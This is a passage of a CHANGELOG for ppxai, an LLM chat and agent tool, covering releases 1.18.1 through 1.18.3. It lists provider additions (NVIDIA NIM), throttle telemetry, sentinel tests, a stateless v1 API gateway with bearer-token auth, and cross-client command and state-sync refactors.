- **Sentinel test suite for CommandResult serialization** (`tests/test_command_result_serialization.py`, 87 parametrized cases). Walks `CommandResult.__subclasses__()` recursively and asserts: (1) every dataclass field appears in the result of `to_dict()`, with a copy-pasteable override stub in the failure message; (2) the wire-format `type` field is the concrete subclass name (renderer dispatch key); (3) every subclass has an explicit handler in `result-renderer.js` (or appears in `_SIDE_EFFECT_DRIVEN` opt-out for types that ride a side-effect kind); (4) every subclass has a case branch in VSCode's `commandRenderer.ts` switch. Plus tests that nested-result containers (`CompositeResult.results`, `ToolExecutionResult.artifacts`) recurse via the children's own `to_dict()`. The class of bug that hit us 13 times historically (CompositeResult v1.18.3, TreeResult + DirectoryListingResult/DirectoryTreeResult v1.18.4 first pass, then 10 more this branch) is now structurally caught at PR-time, not in production.

- **Cwd-grounding sentinel test suite** (`tests/test_cwd_grounding.py`, 13 cases). Pins every cwd-relevant tool's output shape: `list_directory` header, `search_files` searched-dir grounding, `execute_shell_command` `[cwd: /path]` header (with non-zero exit code variant + stderr-only separator), `display_file` resolved-path message, all four editor tools' success messages quoting the resolved absolute path. Plus a programmatic verification of the v1.18.x AppState→prompt sync invariant: `test_tools_prompt_includes_current_working_directory` asserts `Current Working Directory: /path/after/cd` appears in the system prompt verbatim AND the strengthened "ONLY source of truth" instruction is present. Next time anyone reports "the LLM doesn't know my cwd," running these tests instantly distinguishes "the prompt is wrong" (test fails → bug in our sync layer) from "the LLM didn't obey" (test passes → model issue, not infra).

## [1.18.3] - 2026-05-03

### Added

- **NVIDIA NIM provider goes first-class.** `ppxai-config.json` and `ppxai-config.example.json` ship a `nvidia` provider entry pointing at `https://integrate.api.nvidia.com/v1` with 12 curated models (NVIDIA-portal-recommended per-model `generation_params` — temp varies 0.2–0.7, top_p 0.8–0.95). Native tool calling default; `qwen2.5-coder-32b-instruct` overrides to `prompt_based`. Tier A 36-test benchmark sweep (2026-05-01) on the four healthy models: `qwen/qwen3.5-122b-a10b` 77.4% (best overall), `qwen3-next-80b-thinking` 76.6%, `qwen3-next-80b-instruct` 68.3%. The `qwen/qwen3-coder-480b` 19% result was rate-limit-contaminated on free tier — see Item 17 in [DEBT-INVENTORY-v1.18.3.md](docs/archive/DEBT-INVENTORY-v1.18.3.md).
- **`EventType.PROVIDER_THROTTLED` typed event.** New event distinguishes provider-side rate-limit / quota errors (HTTP 403 / 429) from generic model failures. `BaseProvider._classify_throttle()` produces a structured `{status_code, provider, model, message, retry_after}` payload. `openai_compat.py` emits `PROVIDER_THROTTLED` instead of `ERROR` when classification matches; `chat.py` treats both events identically on the abort path but tags `reason="provider_throttled"` in `AGENT_RUN_ERROR` so post-mortems can distinguish quota blocks from genuine failures. `_format_error()` 403 branch refined: NIM's "Operation not allowed" body produces "Provider quota / permission error... wait, switch model, or use paid tier" instead of a generic API-error wrapper. ppxaide TUI's `stream_handler.py` maps the new event onto `ENGINE_ERROR` with a dict-aware unwrap so the user sees the recovery hint, not the raw payload dict. (Tier 1 #2)
- **`extra_body` config pass-through.** New `ppxai/config/providers.py::get_extra_body()` resolves a per-provider / per-model `extra_body` dict (provider defaults, model overrides win on conflict; `__comment_*` keys stripped). `BaseProvider._get_extra_body()` is a thin instance wrapper. `openai_compat.py` forwards via `client.chat.completions.create(extra_body=...)` only when non-empty (empty dict skipped to avoid breaking strict endpoints). Unblocks Qwen3.5 / GLM `chat_template_kwargs.enable_thinking` toggle without forking the engine; future-proofs for vLLM-only parameters and other vendor-specific runtime knobs. (Tier 1 #1)
- **Seven `ModelProfile` entries for namespaced NIM IDs.** `*/qwen3-coder-480b*` (Tier S, parallel_tool_calls), `*/qwen3.5-122b*` (Tier A — NIM benchmark 77.4%), `*/qwen3.5-397b*` (Tier B provisional), `*/llama-3.3-nemotron*` (Tier B, supports_reasoning), `*/mistral-large-3*` (Tier B), `*/devstral-2*` (Tier B). Pre-fix, the existing `qwen3-coder*` (no leading `*/`) only matched non-namespaced IDs, so `qwen/qwen3-coder-480b-a35b-instruct` fell back to default. Sentinel test class `TestNvidiaNimProfiles` in `tests/test_model_profiles.py`. (Tier 1 #3)
- **`reasoning_trigger` per-model in-prompt marker.** NVIDIA's `nvidia/llama-3.3-nemotron-super-49b-v1.5` toggles reasoning via `/think` (enable) or `/no_think` (disable) appended to the system message — distinct from `chat_template_kwargs.enable_thinking` (Qwen3.5 / GLM go via `extra_body`). New `get_reasoning_trigger()` config helper + `BaseProvider._apply_reasoning_trigger()` appends the marker to the FIRST system message, idempotent (skipped when already present); when no system message exists, one is prepended carrying just the trigger. nemotron config has `"reasoning_trigger": "/think"` so reasoning fires by default. (Tier 2 #4)
- **Provider-error telemetry in `usage_stats`.** `UsageStorage.record_provider_error(provider, status_code, model)` persists a counter to `~/.ppxai/usage/usage.json` under a new `provider_errors` key (`{count, last_seen, models[]}` per `provider:status_code`). `openai_compat.py` fires it from the `_classify_throttle` path. Best-effort persistence — failures logged at DEBUG and ignored, never breaks chat. Backward-compatible with pre-v1.18.3 usage files. Surfaces "NIM returned 12 quota errors today" without re-running benchmarks; `/usage` rendering is debt Item 16 (data accumulates from v1.18.3 onward, no rendering surface yet). (Tier 2 #5)
- **`nvidia:` provider_hint block in `AGENTS.md`** (repo + home) — runtime guidance for models served via NIM: native tool calling, no-loop on "Operation not allowed" 403, free-tier quota awareness, batched chains for long agentic work.
- **41 new tests across 5 files (NIM Tier 1 + Tier 2).** `tests/test_model_profiles.py::TestNvidiaNimProfiles` (8 sentinels), `tests/test_provider_throttle.py` (9 classification + message-format tests), `tests/test_extra_body.py` (7 config-layer + provider-wiring tests), `tests/test_reasoning_trigger.py` (9 config + helper tests), `tests/test_usage_provider_errors.py` (8 persistence + backward-compat tests).
- **Cross-provider gap-fill — extends throttle telemetry + `extra_body` to Perplexity, OpenAI-native, Gemini-native.** The NIM Tier 1/2 helpers were designed provider-agnostic but only wired into `openai_compat.py`, so a 429 from any other provider used to emit generic `ERROR` and never increment the persistent `provider_errors` counter. v1.18.3 wires them all through the same contract — Perplexity (both stream paths + `chat_sync_simple`), OpenAI-native (Chat Completions API + Responses API), Gemini-native (custom `_classify_throttle` for `google.genai.errors.APIError` since the base only knows about `openai.APIStatusError`). Reasoning trigger remains NIM/openai-compat-only (no fit elsewhere). +29 tests across `test_perplexity_extras.py` (7), `test_openai_native_extras.py` (11), `test_gemini_extras.py` (11).
- **Version-string drift collapse — 13 patch points → 3 SoTs + sentinel test.** Pre-2026-05 the release script mechanically patched 13 places per release. Reliable inside `/release`, but leaves 13 drift points open *between* releases. v1.18.3 collapses to 3 SoTs (`pyproject.toml`, `ppxai/version.py`, `vscode-extension/package.json`) plus 1 derived (`package-lock.json`) and 2 shields.io badges. Retired locations now read from `ppxai.__version__` at runtime (`event_handler.py`, `logger.py`), link to `releases/latest` in markdown (CLAUDE.md, ROADMAP.md, AGENTS.md, docs/README.md), or use a `<version>` placeholder (READMEs). New `tests/test_version_consistency.py` (14 tests) enforces parity on every commit — drift becomes a CI failure on the contributing PR. `scripts/release.py` slimmed accordingly: `VERSION_FILES` 6 → 3, `VSIX_FILES` + `update_vsix_references` removed, `update_claude_md` / `update_agents_md` / `update_docs_readme` removed. `scripts/validate-release.py` 14 checks → 6 + accepts `unreleased` CHANGELOG placeholder during dev.
- **Engine resilience for live preview workflow.** Three independent fixes from a real demo-app debugging session: (a) **async + cancellable shell tool** (`a746a7c6`) — `subprocess.run` (sync) → `asyncio.create_subprocess_*` so the event loop keeps servicing `POST /interrupt` while a tool runs; trailing `&` / `nohup` detected → `stdin/stdout/stderr=DEVNULL` + `start_new_session=True` so backgrounded uvicorn can't deadlock the captured pipes for 300s. New `_active_subprocesses` registry on `EngineClient` (with `register_subprocess` / `unregister_subprocess` on `ToolEngineProtocol`); `interrupt_stream()` SIGTERMs them. +7 tests. (b) **`CompositeResult.to_dict()` override** (`848b4d99`) — the inherited path emitted only `type/status/message/metadata` and silently dropped the `results` list, so any `/usage` after a NIM throttle was recorded delivered an empty container to web/VSCode. Override recursively serializes each sub-result via its own `to_dict()`. (c) **`/preview` flag wiring** (`61240f0d`) — `--serve [cmd]`, `--proxy port`, `--port N` advertised in `web/shared/commands.js` since v1.17.1 but never reached `handle_preview`; the literal flag string was being resolved as a filepath. New shlex-based `_parse_preview_args`. Web's `open_html_preview` dispatches on `mode` → `openServedPreview` / `openProxiedPreview` / static iframe path; backwards-compatible with the legacy `{served, proxied}` boolean shape. +18 tests.
- **`prompt_text` SideEffectKind** (`74afd5a2`) — companion to v1.18.1's `prompt_quick_pick` for free-text follow-ups when the answer isn't from a finite set. Wire shape `{kind, title, question, command_to_resume, original_args, placeholder}`. Resume protocol mirrors quick-pick (no server continuation state): client re-issues `POST /command/<command_to_resume>` with `args = "<original_args> — <reply>"` (em-dash separator). Web → inline form rendered as a system message. VSCode → `vscode.window.showInputBox({prompt, placeHolder})`. TUI ignores the kind (open-enum invariant); the accompanying `NotificationResult` text serves as the user-visible nudge. First user: `validate_agent_task` rejection — `/agent fix` now auto-resumes the elaboration from web/VSCode without retyping the slash command. +8 tests across `tests/test_prompt_text_side_effect.py`. Closes [docs/archive/TODO-v1.18.2-prompt-text-kind.md](docs/archive/TODO-v1.18.2-prompt-text-kind.md).
- **`POST /v1/oneshot` — first endpoint of a new v1 API gateway tier** (`38c2743d`). Stateless single-turn LLM call — no session, no streaming, no history. Designed for external agents (classifiers, routers, structured-extraction pipelines) that want ppxai-server as a thin LLM gateway without managing sessions per call. `OpenAICompatibleProvider.oneshot()` builds messages, applies `_apply_reasoning_trigger`, forwards `extra_body` from config (so vendor knobs like NIM `chat_template_kwargs.enable_thinking` carry through). Request-level `response_format` / `max_tokens` / `temperature` win over per-model config. Returns `{content, finish_reason, model, provider, usage}`. v1 supports `OpenAICompatibleProvider` (covers `local`, `custom`, NIM, vLLM, Ollama, OpenRouter); native OpenAI / Perplexity / Gemini providers grow `oneshot()` in subsequent releases. +14 tests.
- **v1 API gateway tier with semver-style stability commitments.** Two-tier separation: `/v1/<endpoint>` is the stable external-facing surface; `/<endpoint>` (no prefix) is internal and evolves with ppxai's own clients. Required fields don't disappear, new optional fields can be added, documented status codes are stable. Breaking changes ship as `/v2/<endpoint>` with a deprecation window. New [docs/api-gateway.md](docs/api-gateway.md) documents the policy, threat model for auth, deployment-shape table, and the future direction (multi-token `/v1/tokens` registry, OIDC/JWT validation under `/v1/auth/...`).
- **Bearer-token auth middleware** (`9953b1df`) — opt-in via `PPXAI_API_TOKEN` env var; default off so localhost desktop UX is unchanged. When set, every non-OPTIONS request needs `Authorization: Bearer <token>` matching the value or gets `401` with `WWW-Authenticate: Bearer realm="ppxai"`. Token read on every request (rotation friendly). Empty / whitespace values treated as auth disabled (prevents lockout from a stray empty config). CORS preflight exempted (browsers don't send Authorization on OPTIONS by spec). Authorization scheme parsed case-insensitively per RFC 7235. Single shared token in v1; multi-token registry under `/v1/tokens` and OIDC/JWT direction documented as future work. +19 tests across `tests/test_auth_middleware.py`.
- **Release tooling closure** (`f82c9878`) — three confirmed defects from `docs/archive/TODO-release-tooling.md`: (a) `wait_for_ci` filters `gh run list --workflow="Build Executables"` so faster concurrent workflows on the same tag (Deploy Documentation, etc.) can't satisfy the gate prematurely (defect #1). (b) `.nvmrc` pins Node 20 to match CI — local test runs that shell out to node match the CI version by default, preventing the next "passes locally, fails in CI" cross-language drift (defect #3 generalisation). (c) `tests/test_release_dry_run.py` (3 tests) pins `merge_to_master_if_needed(..., dry_run=True)` invokes zero subprocess calls + sanity test that `dry_run=False` still calls git (defect #2 acceptance). Closes [docs/archive/TODO-release-tooling.md](docs/archive/TODO-release-tooling.md).

### Changed

- **Release pre-flight green during dev.** `validate-release.py` now accepts either `## [X.Y.Z] - YYYY-MM-DD` or `## [X.Y.Z] - unreleased` as a valid CHANGELOG entry. `release.py` substitutes `unreleased` → today's date as a release-time step (`update_changelog_date`), so the released artifact still carries the actual ship date. Idempotent re-runs are safe.
- **Agent-loop unification TODO re-scoped** (`6f1201ef`) based on 2026-05-03 code investigation. Original premise was partly outdated: `AGENT_BEAT` / `AGENT_RUN_*` events already fire from `engine/chat.py`; web doesn't run a client-side loop (sends `/agent <task>` to `/chat` which gates with `validate_agent_task`); only VSCode's `chatPanel.ts::handleAgentCommand` is the real divergence (~150 LoC). The outer multi-iteration continuation loop in `handle_agent` is meta-orchestration on top of `chat_with_tools`'s inner tool loop. Two design questions named: (A) does the outer loop earn its keep on modern frontier models? (needs instrumentation data, not opinion) (B) where should it run? Now superseded by [ADR 0003](docs/decisions/0003-agent-platform-architecture.md).
- **CLAUDE.md slim 59 KB → 17 KB** (`8a899051`) — Claude Code emits a "large CLAUDE.md will impact performance" warning at 40 KB. Long-form pattern docs extracted to `docs/patterns/*.md` (transactional-state, protocol-dependency-inversion, appstate, command-envelope, state-sync-determinism), `docs/dev-setup.md` (uv resolution, Windows Store Python recovery, PyInstaller flow, corporate-proxy TLS notes), `docs/ppxaide-impl.md` (Textual TUI internals + terminal images), `docs/vllm-notes.md` (Hermes vs Harmony cheat sheet; defers depth to existing `vllm-tool-calling-guide.md`). CLAUDE.md retains project overview, pattern bullet-list with links, codebase stats, install-location table, file tree, common commands, release process summary, key design decisions, "Verify, Don't Assume" rule, commit guidelines, graphify section.

### Internal

- **Sentinel test caught a missing dispatcher entry.** `tests/test_stream_handler_dispatch.py::test_every_event_type_is_covered` flagged the new `EventType.PROVIDER_THROTTLED` as missing from `stream_handler.py::EVENT_MAP`. Fixed by mapping it to `ENGINE_ERROR` (chat.py treats them identically) + dict-aware unwrap in `on_engine_error` so users see the recovery hint instead of the raw payload dict. The drift test did its job — added without it, ppxaide would silently log "Unhandled event type" warnings on every NIM 403.
- **Version-consistency sentinel verified end-to-end.** Synthetic drift test (mutate `ppxai/version.py` to "9.9.9" and re-run the sentinel) confirms CI catches the regression.
- **DEBT-INVENTORY-v1.18.3.md filed with 4 new items** (16: `/usage` throttle display, 17: 480b paid-tier rerun, 18: kimi/deepseek/397b probes, 19: example `extra_body` wiring) plus 5 carried over from v1.18.2 (Items 3, 12, 13, 14, 15). All v1.18.3-introduced debt items closed in-branch (Tier 1 #1-3, Tier 2 #4-5, Items 12, 13, 15, 16, 17, 18, 19).
- **Test count: 2866 collected, 9 skipped** (was 2785 at branch start → +81 across the full v1.18.3 scope). Distribution: 41 NIM Tier 1+2 + 29 cross-provider + 14 version-consistency + 25 engine resilience + 8 prompt_text + 14 oneshot + 19 auth + 3 release dry-run.

### Docs

- New [docs/archive/release-notes/release-notes-v1.18.3.md](docs/archive/release-notes/release-notes-v1.18.3.md) covers all ten themes.
- New [docs/DEBT-INVENTORY-v1.18.3.md](docs/archive/DEBT-INVENTORY-v1.18.3.md) (now archived; current debt lives in [docs/debt-inventory.md](docs/debt-inventory.md)).
- New [docs/api-gateway.md](docs/api-gateway.md) — v1 gateway policy, threat model for auth, deployment-shape table, future-direction sketch for multi-token registry / OIDC.
- New `docs/patterns/*.md` — five extracted architecture pattern docs (linked from CLAUDE.md): transactional-state, protocol-dependency-inversion, appstate, command-envelope, state-sync-determinism.
- New `docs/dev-setup.md`, `docs/ppxaide-impl.md`, `docs/vllm-notes.md` — extracted from CLAUDE.md.
- New [ADR 0003 — Agent platform architecture](docs/decisions/0003-agent-platform-architecture.md) (Status: Proposed). Captures the design space for sub-agents and autonomous (long-running) agents. Three-stage path: Stage 1 instruments outer-loop firing rate; Stage 2 builds `AgentRunRegistry` filesystem layout + background-task agent runs (closes the agent-loop unification TODO as a side effect); Stage 3 ships `spawn_subagent` built-in tool.
- New [ADR 0004 — LLM gateway features](docs/decisions/0004-llm-gateway-features.md) (Status: Accepted). Retroactive rationale for the v1 gateway shipped this release. Three sub-decisions accepted (path-versioned `/v1/...`, stateless `oneshot` bypassing `EngineClient`, opt-in single-token auth) with six "why this not that" alternatives explicitly considered and rejected.
- [CLAUDE.md](CLAUDE.md) "Files Updated by Release Script" table slimmed from 12 rows → 6 to reflect the new SoT layout. "Current Version" header replaced with link to `releases/latest`. ROADMAP.md / AGENTS.md / docs/README.md similarly slimmed.

## [1.18.2] - 2026-04-29

### Added

- **Tier 1 observability pass.** Three production silent paths gained log lines so the next investigation isn't blind:
  - `POST /command/{name}` now emits `HTTP POST /command/{name} from session={id} args={preview}` (INFO) plus `ok` + side-effect count (DEBUG) and a WARNING for unknown commands. Args truncated to 120 chars so noisy `/agent` prompts don't dominate the log. Pre-v1.18.2, the canonical v1.18.1 dispatch path was invisible — the exact regression the unification was built to detect would have slipped through silently. (Item 7)
  - `GET /state` now emits `HTTP GET /state from session={id}`. Pre-fix, the route was silent — a 21-min webapp session showed zero observable `/state` hits despite 5 provider switches and likely focus changes; we couldn't tell whether visibilitychange / focus re-anchor was broken or just silent. Wiring verified byte-identical between deployed `~/.ppxai/web/app.js` and repo source. (Item 9)
  - Version banner build-info injection. `version.py::_build_info()` checks for an optional `ppxai/_build_info.py` (gitignored, written by new `scripts/write_build_info.py` from current git state) before falling back to runtime probes. PyInstaller binaries can now report real commit + build-time UTC instead of "n/a, n/a". Wiring into release tooling deferred — mechanism is ready, integration is one line. (Item 8)
- **`EngineClientProtocol` in `ppxai/engine/types.py`.** Enumerates ~30 properties/methods commands actually call on the engine, grouped functionally (AppState access, provider/model switching, working dir, tools/agent management, bootstrap/context, checkpoints, chat). `commands/protocol.py` and `commands/context.py` now type against the protocol; both files dropped `from ..engine.client import EngineClient`. Sentinel tests in `tests/test_engine_client_protocol.py` pin: real `EngineClient` satisfies the protocol structurally (`isinstance` runtime check), no inheritance, neither file imports the concrete class. **Verified via graphify rebuild:** `protocol.py` → `EngineClient` edges 21 → 4 (~80% reduction); total `EngineClient` inbound 56 → 39. (Item 10)
- **VSCode extension bundled via esbuild.** New `vscode-extension/esbuild.js` (cross-platform, pure Node). `npm run typecheck` (tsc --noEmit) + `npm run package` (esbuild --production) replace the prior `npx tsc -p ./` flow. `vscode:prepublish` runs the production bundle so `vsce package` always ships minified. `.vscodeignore` rewritten to ship `dist/` + `media/` + `resources/` only. CI gains a 500 KB VSIX size-budget gate to catch accidental bloat. **Results: 1.1 MB → 128 KB VSIX (−88%); 804 → 15 files (−98%); `vsce package` warning gone.** (Item 5)
- **Contract-based `resolveWebviewView` refactor.** The 98-line monolith in `vscode-extension/src/chatPanel.ts` (criticality 0.723 in the gpt-5.5 review-graph; singleton community in the graphify VSCode subtree) becomes a 21-line orchestrator composing four typed contracts at module level: `WebviewMessage` discriminated union (16 variants), `WebviewMessageHandlers = Required<...>` exhaustive dispatch table, `configureWebview()`, `installMessageRouter()` returning Disposable, `installFocusReanchor()` returning Disposable. Adding a message type requires extending the union and adding a map entry — the type system enforces both. (Item 2)
- **`tui/session_restore_ops.py` extracted from `tui/app.py`** (272 LoC ops module). Mirrors the engine's `session_ops.py` decomposition pattern. `app.py` shrinks 1947 → 1744 LoC. `_check_session_restoration` and `_restore_session` become thin wrappers calling into the ops module. Same shape applied to TUI as v1.17.x applied to engine and v1.17.4 applied to server. (Item 1, narrowed)
- **`ADR 0002` — CommandContext three-pattern split.** Documents why Rich uses Pattern A (`__getattr__` proxy via `RichCommandContext(handler)`), Textual passes `self` directly (no adapter), and Server uses Pattern B (explicit `ServerCommandContext` delegating against `EngineClientProtocol`). Pins the rationale so reviewers don't re-litigate. Triggers to revisit: 4th context type, 5+ new CommandContext members in one release, or external SDK consumer needing `commands/`.
- **GPT-5.5 family models registered.** `gpt-5.5`, `gpt-5.5-pro`, `gpt-5.3-codex`, `gpt-5-pro` added to model profiles + benchmark sweep against the gpt-5.4 baseline.
- **`docs/model-selection-guide.md`** — planner/executor selection guide with surgical hint strip validation.
- **Runtime version banner** in Rich/Textual/server logger headers — `ppxai vX.Y.Z (commit X, source Y, python Z, platform W)`. Critical for editable-install setups where a stale Python process can outlive its source.
- **9 new tests in `tests/test_engine_client_protocol.py`** (protocol surface + structural satisfaction + import hygiene).
- **4 new tests in `tests/test_agent_logger_attribute.py`** pinning the Item 11 fix with REAL `EngineClient` (no mocks — the bug existed precisely because mocks substituted the missing attribute).

### Changed

- **`commands/agent.py:680` uses `get_logger("tui")` directly** instead of `context.engine_client.logger` (which raised `AttributeError` because `EngineClient` has no `logger` attribute). Pre-fix, the Rich-TUI `/agent <task>` path crashed mid-construction; existing tests substituted `Mock()` for the logger arg, masking the missing attribute. (Item 11)
- **CHANGELOG/CLAUDE.md trim.** CLAUDE.md's accumulated v1.17.x / v1.18.0-in-progress version highlights (~67 lines of marketing copy that duplicated CHANGELOG content) replaced with a short pointer block referencing the durable architectural pattern sections + ADRs. Net change: +14 lines (added discipline rules — verify-both-directions, graphify noise hygiene, subtree-build pattern).
- **`commands/context.py` documentation rewritten** to describe the actual three-pattern architecture (Pattern A proxy for Rich, no adapter for Textual, Pattern B explicit for Server). Old docstring claimed `TextualCommandContext` was the Textual adapter — but it was dead code never wired into `app.py`.
- **`docs/architecture.md`** updated to drop stale `TextualCommandContext` reference + document the three-pattern split with pointer to ADR 0002.
- **`gpt-5.5-mini` becomes the default OpenAI `default_model` and `coding_model`** (was `gpt-4.1-mini` and `gpt-5.1-codex-mini` respectively).
- **Engine `chat_with_tools` per-turn usage flush.** Rich + Textual TUIs now call `save_usage_to_persistent_storage()` per turn, matching server-side behaviour. Pre-fix, TUI usage tracking only flushed on `/save` or session exit — losing data on Ctrl+C interrupt or crash.

### Fixed

- **Orphan tool_calls cleanup.** Ctrl+C mid-tool-iteration left assistant messages with `tool_calls` but no following `tool` role messages — the next API call rejected the malformed conversation history. `validate_and_fix_alternation` now drops orphans, and the test suite gained a regression for it.
- **`session.load()` rejects path-traversal names** (`..`, absolute paths, embedded separators). 21 persistence tests added covering write-failure propagation, symlinks, state-pointer staleness, and concurrent IO.
- **`usage_by_model` round-trip on session load.** Pre-fix, `session.load()` was wiping `usage_by_model` and `tool_calls` because deserialization rebuilt them as empty containers. Fix hydrates both from the persisted JSON.
- **Latent `agent.py:680` `AttributeError`** on Rich TUI `/agent <task>` — see Item 11 above.
- **7 `TestKillPreviewBackend` failures on Windows** — the tests `patch("ppxai.server.state.os.getpgid")` etc., but those attributes don't exist on Windows so `unittest.mock.patch()` raised `AttributeError` before the test body ran. Added `@_unix_only` skipif decorator with documentation. The `kill_preview_backend` Windows branch (`process.terminate()`) IS cross-platform and tested separately; only the Linux signal-handling branch tests can't mock on Windows.
- **`gemini` provider None-iter defensive guards** in `_convert_tools_to_gemini` and adjacent methods.
- **`container.py:104` audited** as by-design abstract base + regression test added.

### Internal

- **`.graphifyignore` exclusions added** (`tests/`, `benchmarks/`, `scripts/`, `examples/`, `docs/archive/`). Pre-fix, a single `tests/test_tui.py` (4,788 LoC) drove 71-79% of the "god class" edges on `PPXAIDEApp` / `MessageBox` / `ChatView`, biasing whole-repo god-node ranking with test-coverage volume. Whole-repo graph 11,628 → 4,481 nodes (−61%); 46,971 → 16,602 edges (−65%). Post-exclusion top hubs reflect actual architecture (`EventType`, `CommandResult`, `SessionManager`, `BaseTool`, `BaseProvider`, `ToolManagerProtocol`).
- **Subtree-build script** used multiple times this branch (`engine`, `server`, `commands`, `vscode`, `tui`) to surface subsystem-internal structure that the whole-repo graph hides. Pattern documented in CLAUDE.md graphify section.
- **Verify-don't-assume both directions.** When a signal flags X as a problem AND when someone pushes back saying the signal is wrong, both readings need the same Tier-2-style verification (production-code-only inbound counts, channel-ratio inspection, source-code grep). Pattern-matched three times before discipline pinned: `EngineClient` (Tier 2 — turned out to be design working as intended), `ChatViewProvider` (Item 2 — turned out to be a real refactor), `PPXAIDEApp` (Item 1 — turned out to be test inflation).
- **476 tests added across the gpt-5.5 critique sweep.** Test count: 2591 → 3067 passing, 9 skipped (the 7 Unix-only `TestKillPreviewBackend` + 2 pre-existing). Coverage now spans server/state.py (28 tests across 4 classes), `_execute_ai_task` (20 tests across 7 sub-cases), tool security + `docs/consent-contract.md` (18 tests), server route edges (17 tests), session persistence (44 tests across multiple files), benchmark CI gate (9 tests).
- **Dead `TextualCommandContext` class deleted** from `commands/context.py`. Created v1.15.0, never wired into `app.py` (which passes `self` directly), survived 13 releases as dead code. Detection during Item 10's protocol enumeration.
- **CommandContext methods on `PPXAIDEApp` retained** (16 inline methods, ~100 LoC). They're the actual Pattern A implementation, NOT boilerplate to remove. ADR 0002 documents this.
- **DEBT-INVENTORY-v1.18.2.md** is the canonical home for deferred items. 9 items closed in this branch (Items 1, 2, 4, 5, 6, 7, 8, 9, 10, 11). Item 3 (k8s session-manager security tests) remains trigger-deferred — to be addressed when in k8s context environment so tests can be exercised end-to-end.

### Docs

- New [docs/archive/release-notes/release-notes-v1.18.2.md](docs/archive/release-notes/release-notes-v1.18.2.md).
- New [docs/decisions/0002-command-context-three-pattern-split.md](docs/decisions/0002-command-context-three-pattern-split.md) (second ADR).
- New [docs/model-selection-guide.md](docs/model-selection-guide.md).
- New [docs/consent-contract.md](docs/consent-contract.md) (security boundary for tool execution).
- [CLAUDE.md](CLAUDE.md) trimmed obsolete version-marketing; gained verify-both-directions discipline + graphify noise-hygiene + subtree-build pattern guidance + pointer to ADR 0002.
- [docs/architecture.md](docs/architecture.md) updated for the three-pattern CommandContext split.

## [1.18.1] - 2026-04-25

### Added

- **Command-dispatch unification (Option A).** Every slash command now flows through `POST /command/<name>` via the Python `CommandFactory`. Web's `command-dispatcher.js` and VSCode's `chatPanel.ts:handleSlashCommand` are thin shells over the v1 wire envelope `{ok, result, side_effects, events, version}`. The pre-v1.18.1 35-case switches in both clients (~775 LoC web, ~557 LoC VSCode) are gone. Where command logic previously lived twice — once in Python, once in JS/TS — there is now one source of truth. See [docs/archive/TODO-v1.18.1-command-unification.md](docs/archive/TODO-v1.18.1-command-unification.md).
- **`SideEffectKind` taxonomy (15 kinds).** Side-effects name the user's intent, not the rendering: `open_editor`, `open_viewer`, `show_image`, `show_pdf`, `reveal_in_explorer`, `open_terminal`, `run_shell`, `open_html_preview`, `refresh_file_tree`, `set_theme`, `copy_to_clipboard`, `attach_file`, `prompt_quick_pick`, `notify`, `vscode_delegate`. Web builds panels (xterm.js, CodeMirror, iframe); VSCode delegates to first-party APIs (`createTerminal`, `showTextDocument`, `executeCommand('vscode.open')`). Open-enum invariant — clients ignore unknown kinds. Taxonomy sentinel test (`tests/test_command_envelope.py`) pins the v1.18.1 set.
- **`prompt_quick_pick` resume protocol.** Per ADR `docs/decisions/0001-keys-command-cross-client.md` Q3 (b): the chosen `value` IS the literal next args. Client re-issues `POST /command/<command_to_resume>` with `args=<chosen value>`; no server-side continuation state. Used by `/show @query`, `/edit <missing>`, future free-text follow-ups.
- **State-sync determinism — Phase A (visibility re-anchor).** Web `document.visibilitychange → visible` and VSCode `vscode.window.onDidChangeWindowState → focused` fetch `GET /state` and feed the snapshot through `AppState`. Brings sleep-recovered tabs / focus-restored windows back in sync without waiting for the next chat. Shared `_reanchorFromServer` helper across both clients; parity test in `tests/test_vscode_visibility_reanchor.py`.
- **State-sync determinism — Phase B (REST piggyback).** State-mutating REST routes wrap their response in `with_drained_events(payload, engine)` so any `state_sync` events queued by the handler ride along on the same response. Clients drain `envelope.events[]` through the same dispatcher that handles live SSE events. `engine.set_working_dir`, `/cd` factory route, `/sessions/load`, etc. now reach the AppState mirror within one round-trip — no longer waiting for the next `/chat` to open an SSE generator.
- **State-sync determinism — Phase C (file tree subscribes to AppState).** Web's file tree consumes `state.workingDir` via `AppState.on()` instead of caching `_fileTreeCurrentPath`. Eliminates the 300ms debounce that masked drift; the tree refreshes in lockstep with cwd changes from any source.
- **State-sync determinism — Phase D (`cwd_anchor` 409 conflict).** `/files/read|write|image` accept an optional `cwd_anchor` argument (the `working_dir` the client thinks the relpath was captured against). Server returns `409 Conflict` with `{expected, actual, events}` on drift. Web file-view widgets and VSCode's `chatPanel.handleCwdAnchorMismatch` recover by draining the events and surfacing a notice — drift becomes named, surfaced, and recoverable instead of a silent "404 file not found".
- **Server-side `validate_agent_task` shared safety gate.** Pre-v1.18.1, the `min_task_words` check existed only in the TUI factory path; web users running `/agent fix` via `streamChat` hit `/chat` directly and the LLM-with-tools just went — a real safety gap. v1.18.1 centralises validation in `ppxai/commands/agent.py::validate_agent_task` and applies it from both `/chat` (when the message starts with `/agent `) and the factory's `handle_agent`. Friendlier rejection: `NotificationResult(WARNING)` framed as a question with concrete examples instead of a red error.
- **Rich `/spec` templates ported to factory.** Pre-v1.18.1, `/spec` returned a 5-line stub from the factory while VSCode had ~50-line rich templates inline. The full templates (api / cli / lib / algo / ui) + guidelines now live in `ppxai/commands/system.py::handle_spec`; all four clients see identical content. VSCode's client-side `handleSpecCommand` is gone.
- **VSCode `sideEffectsHandler.ts` + `commandRenderer.ts`.** Two new helper modules (~485 LoC total) translate envelope `result` → systemMessage and `side_effects` → vscode.* APIs (createTerminal, showTextDocument, executeCommand). Lazy-init from `ChatViewProvider`; webview stays a thin display surface.
- **`ADR 0001` — `/keys` command cross-client convention.** First architectural decision record under `docs/decisions/`. Establishes the convention for future ADRs and pins the cross-client routing for `/keys` (TUI in-process, web/VSCode via `vscode_delegate`).
- **`pypdfium2` replaces `pdf2image+poppler`.** Page rasterization (`GetPdfPageImageTool`) and PPTX slide rendering (`render_pptx_slides`) now use pure-wheel bindings to Google's PDFium — no system binary required, PyInstaller binaries are self-contained on every platform. License: BSD-3 OR Apache-2.0. Two tests previously skipped on dev machines without poppler now run unconditionally.

### Changed

